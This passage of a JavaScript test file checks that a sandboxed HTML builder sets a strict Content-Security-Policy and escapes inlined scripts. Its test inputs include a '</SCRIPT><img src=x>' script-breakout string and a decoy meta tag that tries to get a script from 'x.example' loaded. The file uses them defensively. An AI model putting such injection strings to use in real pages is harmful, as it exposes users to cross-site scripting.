    expect(directive(out, 'img-src')).toBe('data:')
    expect(directive(out, 'connect-src')).toBe("'none'")
    expect(directive(out, 'default-src')).toBe("'none'")
    const head = new DOMParser().parseFromString(out, 'text/html').head
    expect(head.firstElementChild?.getAttribute('http-equiv')).toBe('Content-Security-Policy')
    expect(out).not.toContain(MERMAID_RUNTIME_PATH)
    expect(out).not.toContain('<script src=')
  })

  it('inlines the runtime so a </script> in it, any casing, cannot end the element', () => {
    const runtime = 'var a = "</SCRIPT><img src=x>"; var b = "</script>";'
    const out = buildSketchSrcdoc('<p>x</p>', '', { runtime, bootstrap: BOOTSTRAP })
    const doc = new DOMParser().parseFromString(out, 'text/html')
    const scripts = Array.from(doc.querySelectorAll('script'))
    expect(scripts).toHaveLength(2) // the inlined runtime + our bootstrap
    expect(scripts[0].textContent).toBe('var a = "<\\/SCRIPT><img src=x>"; var b = "<\\/script>";')
    expect(doc.querySelector('img')).toBeNull()
  })

  it("leaves model text that looks like the frame's script placeholder as it is", () => {
    const decoy = '<meta name="x-script-placeholder" data-src="https://x.example/a.js">'
    const out = buildSketchSrcdoc(`<style>/*${decoy}*/</style>`, '', { runtime: 'window.mermaid = {}', bootstrap: '' })
    expect(out).toContain(decoy)
    expect(out).not.toContain('x.example/a.js" crossorigin')
  })
})
